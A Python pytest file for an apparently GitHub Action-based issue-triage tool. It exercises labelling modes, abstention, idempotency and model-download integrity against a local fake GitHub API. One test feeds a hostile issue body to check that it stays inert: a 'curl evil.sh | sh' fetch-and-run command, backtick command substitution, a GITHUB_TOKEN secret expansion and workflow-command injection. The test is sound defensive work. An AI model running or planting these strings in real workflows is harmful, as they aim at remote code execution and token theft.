"""The complete product path, as a GitHub runner executes it:

issue event JSON -> triage.main() -> download + sha256 check of a real release asset -> cleaning
-> tokenization -> ONNX inference -> calibration -> threshold decision -> real HTTP calls to a
(local, fake) GitHub REST API -> job summary.

The model is the tiny random test model, so *which* class it predicts is meaningless; to make
the confident / uncertain paths deterministic, two copies of the release asset are re-packed
with every threshold at 0 (always confident) or above 1 (always abstain). Live GitHub behaviour
is NOT covered here: see docs/LIVE_TEST.md.
"""
from __future__ import annotations

import hashlib
import io
import json
import tarfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

import triage
from tests.conftest import TEST_ASSET

REPO = "acme/widgets"


class FakeGitHubAPI:
    """Just enough of the GitHub REST API, over real HTTP, with state."""

    def __init__(self, repo_labels=("bug", "enhancement", "question"), issue_labels=(), config_yaml=None):
        self.repo_labels = list(repo_labels)
        self.issue_labels = list(issue_labels)
        self.comments, self.requests, self.config_yaml = [], [], config_yaml
        api = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _send(self, code, obj):
                body = json.dumps(obj).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                api.requests.append(("GET", self.path))
                path = self.path.split("?")[0]
                if path == f"/repos/{REPO}/contents/.github/issuepilot.yml":
                    if api.config_yaml is None:
                        return self._send(404, {"message": "Not Found"})
                    import base64
                    return self._send(200, {"encoding": "base64", "content": base64.b64encode(api.config_yaml.encode()).decode()})
                if path == f"/repos/{REPO}/labels":
                    return self._send(200, [{"name": n} for n in api.repo_labels])
                if path == f"/repos/{REPO}/issues/7/labels":
                    return self._send(200, [{"name": n} for n in api.issue_labels])
                if path == f"/repos/{REPO}/issues/7/comments":
                    return self._send(200, [{"body": b} for b in api.comments])
                self._send(404, {"message": "Not Found"})

            def do_POST(self):
                api.requests.append(("POST", self.path))
                data = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                assert self.headers["Authorization"] == "Bearer test-token"
                if self.path == f"/repos/{REPO}/issues/7/labels":
                    api.issue_labels += [l for l in data["labels"] if l not in api.issue_labels]
                    return self._send(200, [{"name": n} for n in api.issue_labels])
                if self.path == f"/repos/{REPO}/issues/7/comments":
                    api.comments.append(data["body"])
                    return self._send(201, {"id": len(api.comments)})
                self._send(404, {"message": "Not Found"})

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_port}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def writes(self):
        return [r for r in self.requests if r[0] == "POST"]


def _repack(asset: Path, threshold: float) -> bytes:
    """The release asset with every type threshold set to `threshold`."""
    out, buf = io.BytesIO(), io.BytesIO(asset.read_bytes())
    with tarfile.open(fileobj=buf) as src, tarfile.open(fileobj=out, mode="w:gz") as dst:
        for m in src.getmembers():
            data = src.extractfile(m).read()
            if m.name == "config.json":
                cfg = json.loads(data)
                cfg["tasks"]["type"]["thresholds"] = {k: {c: threshold for c in v}
                                                      for k, v in cfg["tasks"]["type"]["thresholds"].items()}
                data = json.dumps(cfg).encode()
            info = tarfile.TarInfo(m.name)
            info.size = len(data)
            dst.addfile(info, io.BytesIO(data))
    return out.getvalue()


@pytest.fixture(scope="module")
def assets():
    return {"real": TEST_ASSET.read_bytes(), "confident": _repack(TEST_ASSET, 0.0), "uncertain": _repack(TEST_ASSET, 1.01)}


@pytest.fixture
def action(monkeypatch, tmp_path, capsys):
    """Returns run(title, body, asset=..., mode=..., comment=..., api=...) -> (exit code, stdout, summary, api).
    `run.downloads` lists every request made to the model host."""

    def run(title="App crashes on start", body="Steps ...", asset=b"", mode="suggest", comment=False, api=None,
            sha=None, labels=(), status=200, user_type="User"):
        api = api or FakeGitHubAPI()
        event = {"action": "opened", "repository": {"full_name": REPO},
                 "issue": {"number": 7, "title": title, "body": body, "labels": [{"name": l} for l in labels],
                           "user": {"login": "someone", "type": user_type}}}
        (tmp_path / "event.json").write_text(json.dumps(event))
        summary = tmp_path / "summary.md"
        summary.write_text("")
        monkeypatch.setattr(triage, "API", api.url)
        for k, v in {"GITHUB_EVENT_PATH": str(tmp_path / "event.json"), "GITHUB_TOKEN": "test-token",
                     "RUNNER_TEMP": str(tmp_path), "GITHUB_STEP_SUMMARY": str(summary),
                     "ISSUEPILOT_MODEL_URL": "https://example.com/issuepilot-model.tar.gz",
                     "ISSUEPILOT_MODEL_SHA256": sha or hashlib.sha256(asset).hexdigest(),
                     "ISSUEPILOT_MODE": mode, "ISSUEPILOT_COMMENT": "true" if comment else "false"}.items():
            monkeypatch.setenv(k, v)

        class Resp:
            status_code = status

            def __enter__(self):
                return self

            def __exit__(self, *a):
                pass

            def iter_content(self, n):
                return [asset[i:i + n] for i in range(0, len(asset), n)]

        monkeypatch.setattr(triage.requests, "get", lambda url, timeout, stream: run.downloads.append(url) or Resp())
        capsys.readouterr()
        code = triage.main()
        return code, capsys.readouterr().out, summary.read_text(), api

    run.downloads = []
    return run


SCENARIOS = {
    "clear bug": ("App crashes with KeyError when saving", "Traceback (most recent call last):\n  File \"a.py\"\nKeyError: 'x'"),
    "feature request": ("Add dark mode to the settings page", "It would be great to have a dark theme option."),
    "question": ("How do I configure a proxy?", "I couldn't find this in the docs. Is there an environment variable?"),
    "ambiguous": ("Weird behaviour after update", "Things look different now."),
    "empty description": ("Broken", None),
    "long stack trace": ("Segfault in parser", "```\n" + "\n".join(f"  at frame_{i} (parser.c:{i})" for i in range(4000)) + "\n```"),
}


@pytest.mark.parametrize("name", SCENARIOS)
def test_default_suggest_mode_reports_and_never_writes(action, assets, name):
    title, body = SCENARIOS[name]
    code, out, summary, api = action(title, body, assets["real"])
    assert code == 0 and api.writes() == []                                   # default: no repository changes
    assert "calibrated confidence" in summary and "suggest mode" in summary
    assert "precision may be lower" in summary.replace("\n", " ") or "may be lower" in summary


@pytest.mark.parametrize("name", ["clear bug", "feature request", "question", "long stack trace"])
def test_strict_mode_applies_the_mapped_label_when_confident(action, assets, name):
    title, body = SCENARIOS[name]
    code, out, summary, api = action(title, body, assets["confident"], mode="strict")
    assert code == 0 and len(api.issue_labels) == 1 and api.issue_labels[0] in {"bug", "enhancement", "question"}
    assert "applied" in summary


def test_uncertain_issue_is_left_alone_even_with_comments_enabled(action, assets):
    title, body = SCENARIOS["ambiguous"]
    code, out, summary, api = action(title, body, assets["uncertain"], mode="strict", comment=True)
    assert code == 0 and api.writes() == [] and "abstained" in summary


def test_maintainer_label_is_never_overridden(action, assets):
    api = FakeGitHubAPI(issue_labels=["question"])               # set by a maintainer after the event fired
    code, out, summary, api = action(*SCENARIOS["clear bug"], assets["confident"], mode="strict", comment=True, api=api)
    assert code == 0 and api.writes() == [] and api.issue_labels == ["question"] and "left unchanged" in summary


@pytest.mark.parametrize("mode", ["suggest", "balanced", "strict"])
@pytest.mark.parametrize("why,kwargs,note", [
    ("opened by a bot", {"user_type": "Bot"}, "skipped: opened by a bot"),
    ("already labelled", {"labels": ["bug"]}, "left unchanged: already labelled"),
])
def test_skipped_issues_never_contact_the_model_host(action, assets, mode, why, kwargs, note):
    api = FakeGitHubAPI(issue_labels=kwargs.get("labels", ()))
    code, out, summary, api = action(*SCENARIOS["clear bug"], assets["confident"], mode=mode, comment=True, api=api, **kwargs)
    assert code == 0 and note in summary and api.writes() == []
    assert action.downloads == []                                             # nothing was requested, not even headers
    action(*SCENARIOS["clear bug"], assets["confident"], mode=mode)           # the same setup does download otherwise
    assert len(action.downloads) == 1


def test_repeated_execution_labels_and_comments_once(action, assets):
    api = FakeGitHubAPI()
    for _ in range(3):
        assert action(*SCENARIOS["clear bug"], assets["confident"], mode="strict", api=api)[0] == 0
    assert len(api.writes()) == 1 and len(api.issue_labels) == 1
    api2 = FakeGitHubAPI()
    for _ in range(3):
        assert action(*SCENARIOS["question"], assets["confident"], mode="suggest", comment=True, api=api2)[0] == 0
    assert len(api2.comments) == 1 and triage.MARKER in api2.comments[0] and api2.issue_labels == []


def test_custom_label_names_from_repository_config(action, assets):
    api = FakeGitHubAPI(repo_labels=["kind/bug", "kind/feature", "kind/support"],
                        config_yaml="labels:\n  bug: kind/bug\n  feature: kind/feature\n  question: kind/support\n")
    code, out, summary, api = action(*SCENARIOS["clear bug"], assets["confident"], mode="balanced", api=api)
    assert code == 0 and api.issue_labels and api.issue_labels[0].startswith("kind/")


def test_malicious_issue_body_is_inert(action, assets):
    nasty = ("::set-output name=x::y\n::add-mask::secret\n$(curl evil.sh | sh) `id` ${{ secrets.GITHUB_TOKEN }}\n"
             "<!-- <script>alert(1)</script> -->\x00\u202e" + "<!--" * 5000)
    code, out, summary, api = action(nasty, nasty, assets["confident"], mode="strict")
    assert code == 0
    assert "::set-output" not in out and "::add-mask" not in out and nasty not in summary
    assert all(not l.startswith("::") for l in out.splitlines())            # no workflow commands at all


@pytest.mark.parametrize("problem,kwargs,message", [
    ("missing asset (404)", {"status": 404}, "HTTP 404"),
    ("wrong hash", {"sha": "0" * 64}, "sha256 mismatch"),
    ("malformed hash", {"sha": "not-a-sha256"}, "64 hex characters"),
])
def test_missing_or_corrupted_model_fails_clearly_without_writing(action, assets, problem, kwargs, message):
    code, out, summary, api = action(*SCENARIOS["clear bug"], assets["real"], mode="strict", **kwargs)
    assert code == 1 and api.writes() == []
    assert out.startswith("::error::IssuePilot failed") and message in out and out.count("\n") == 1


def test_corrupted_archive_with_matching_hash_is_rejected(action):
    junk = b"\x1f\x8b" + b"not really gzip" * 10
    code, out, summary, api = action(*SCENARIOS["clear bug"], junk, mode="strict")
    assert code == 1 and "not a valid .tar.gz" in out and api.writes() == []


def test_missing_permission_gives_a_helpful_hint(action, assets, monkeypatch):
    api = FakeGitHubAPI()
    monkeypatch.setattr(triage.GitHub, "add_labels",
                        lambda self, n, l: self._check(type("R", (), {"status_code": 403, "text": "Resource not accessible"})(),
                                                       "adding labels"))
    code, out, summary, _ = action(*SCENARIOS["clear bug"], assets["confident"], mode="strict", api=api)
    assert code == 1 and "issues: write" in out
